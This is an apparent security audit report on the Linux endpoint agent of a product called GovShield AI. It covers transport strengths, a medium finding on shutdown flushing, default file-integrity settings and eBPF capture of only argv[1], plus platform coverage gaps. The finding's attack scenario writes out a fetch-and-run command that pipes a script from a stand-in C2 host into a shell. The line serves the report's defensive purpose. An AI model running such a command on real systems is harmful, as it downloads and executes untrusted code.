# GovShield AI — Linux Endpoint Sentinel Agent Audit (`agents/linux-endpoint`)

- **Audit Date:** 2026-12-15
- **Component:** `agents/linux-endpoint/` (Go 1.23 daemon + C eBPF CO-RE sensor `bpf/govshield_sensor.bpf.c` + `libbpf` userspace bridge `bpf/govshield_ebpf_bridge.c` + systemd unit `deploy/govshield-agent.service`)
- **Live Execution Status:** **`NOT VERIFIED` (`go` and `clang`/`libbpf` absent in audit container — `HIGH-06`)**. All findings below are derived from direct C/Go source inspection.

---

## 1. Confirmed Strengths

1. **Canonical Contract Alignment (`cmd/agent/main.go:22-70`):** `TelemetryEnvelope` and `HostMeta` match `EventV0` (`packages/contracts/schemas/event-v0.schema.json` and `services/ingest/internal/schema/validator.go`) with explicit `mapKernelKindToEventType` allowlist mapping.
2. **TLS 1.3 mTLS with Zero-Downtime Certificate Hot-Reload (`internal/transport/mtls.go:92-150`):** Enforces `https://`, TLS 1.3 minimum, custom internal CA pool, and reloads rotated X.509 client certificates via `GetClientCertificate` + `os.Stat` mtime checks without restarting the agent.
3. **Gzip Batch Transport + Exponential Backoff with Crypto Jitter (`internal/transport/mtls.go:157-232`):** Retries `5xx`/`429`/network failures with cryptographic jitter while immediately failing non-retryable `4xx` errors.
4. **Offline Resilience (`internal/buffer/ringbuffer.go`, `diskspool.go`):** Combines 4,096-event bounded in-memory ring buffer with 10 MiB on-disk spool fallback so transient disconnects do not drop events during normal runtime.
5. **Safe Read-Only eBPF CO-RE Tracepoints (`bpf/govshield_sensor.bpf.c:1-169`):** Attaches strictly read-only tracepoints (`sys_enter_execve`, `sys_enter_connect`, `sys_enter_unlinkat`, write-filtered `sys_enter_openat`) writing exact 312-byte aligned records to a 1 MiB `BPF_MAP_TYPE_RINGBUF`, with fixed TGID/PID bit-shift (`pid_tgid >> 32`) and safe `bpf_probe_read_user_str`.

---

## 2. Detailed Endpoint Agent Findings

### Finding `MED-05` — Graceful Shutdown Flush Uses Cancelled Context, Empty Default FIM Roots & Limited eBPF Telemetry Depth
- **Unique ID:** `MED-05`
- **Title:** Agent Shutdown `flushRing()` Fails Immediately on Cancelled `ctx`; FIM Defaults Disabled; eBPF Captures Only `argv[1]` and IPv4
- **Severity:** `MEDIUM`
- **Confidence:** `HIGH`
- **Status:** `CONFIRMED`
- **Affected files:** `/agents/linux-endpoint/cmd/agent/main.go`, `/agents/linux-endpoint/bpf/govshield_sensor.bpf.c`
- **Exact code references:**
  - `agents/linux-endpoint/cmd/agent/main.go:142-177, 261-269`: `case <-ctx.Done(): flushRing()` invokes `mtlsClient.SendBatch(ctx, batch)` using the **already-cancelled `ctx`**!
  - `agents/linux-endpoint/cmd/agent/main.go:78-81`: defaults `tenantID` to nil UUID `00000000-0000-0000-0000-000000000000` if `GOVSHIELD_TENANT_ID` unset instead of failing fast or deriving from enrolled X.509 certificate SPIFFE/OU.
  - `agents/linux-endpoint/cmd/agent/main.go:94-102, 210`: `fimRoots` is empty unless `GOVSHIELD_FIM_ROOTS` is explicitly set (leaving File Integrity Monitoring inactive by default).
  - `agents/linux-endpoint/bpf/govshield_sensor.bpf.c:85-92, 118-121`: captures only `argv[1]` (128 bytes) — missing `argv[2..N]` used in living-off-the-land commands (`bash -c "curl ... | sh"`) — and records IPv6 `dst_port` without capturing the 16-byte IPv6 destination address (`dst_ipv6`).
- **Technical evidence:** Direct inspection of `cmd/agent/main.go` and `bpf/govshield_sensor.bpf.c`.
- **Impact:**
  1. Every clean `systemctl stop govshield-agent` or host reboot fails its final mTLS flush with `context.Canceled`, delaying last-gasp forensic events (or losing them if disk spool is unavailable).
  2. Operators deploying the agent without setting `GOVSHIELD_FIM_ROOTS` get zero FIM protection on `/etc/passwd`, `/etc/shadow`, `/etc/ssh/sshd_config`, or `/etc/sudoers`.
  3. Adversaries executing multi-argument shells (`sh -c "<payload>"` where `argv[1]` is `-c` and the payload is in `argv[2]`) evade command-line inspection in eBPF mode, and IPv6 C2 destinations are invisible.
- **Exploitability or failure scenario:** An attacker runs `bash -c "curl https://c2.example/implant.sh | sh"` on a monitored Linux server; the eBPF sensor records `path="/usr/bin/bash"` and `argv="-c"`, missing the malicious `argv[2]` completely so Sigma rules matching `curl | sh` never fire.
- **Recommended remediation:**
  1. Parameterize `flushRing(flushCtx context.Context)` and pass `context.WithTimeout(context.Background(), 5*time.Second)` during `SIGTERM` shutdown.
  2. Fail startup if `GOVSHIELD_TENANT_ID` is unset (or extract it from the enrolled mTLS client cert), and supply safe default Linux FIM paths (`/etc/passwd,/etc/group,/etc/ssh/sshd_config,/etc/sudoers`) when `GOVSHIELD_FIM_ROOTS` is omitted.
  3. Expand `govshield_ebpf_event` (bump struct version cleanly in lockstep with `bridge.go`) to capture bounded `argv[1..4]` (256–512 bytes) and `dst_ipv6[16]` for `AF_INET6`.
- **Required regression tests:** Go test verifying shutdown drain uses a live timeout context and flushes queued events before exit; C/Go eBPF bridge test verifying multi-arg `argv` and IPv6 decoding.
- **Verification criteria:** `go test -race ./...` and `clang -O2 -g -target bpf` compile and pass in CI (`ebpf-sensor-compile` + `go-services`).

---

## 3. Platform & Enterprise Fleet Coverage Assessment

- **Linux (Ubuntu/RHEL/Debian, Kernel 5.8+ BTF):** Real Go agent + eBPF CO-RE + `/proc` fallback + SHA-256 FIM implemented (pending live `go`/`clang` CI verification per `HIGH-06`).
- **Windows & macOS Endpoints:** **Not implemented.** For enterprise or national-scale deployments in Bangladesh ministries/banks where 60–80% of workstations run Windows, GovShield currently has no Windows EDR agent (only syslog/Windows Event collector contracts in the Root Express schema). Pilot scope MUST therefore be explicitly scoped to Linux servers/infrastructure until a Windows agent or signed Winlogbeat/Sysmon mTLS forwarder is added.
- **Packaging & Signing:** CI builds static Go binaries + `SHA256SUMS`, but signed `.deb`/`.rpm` OS packages with GPG signatures, automated self-update verification, and anti-tamper watchdog protection are not yet implemented (required for Enterprise/National scale).
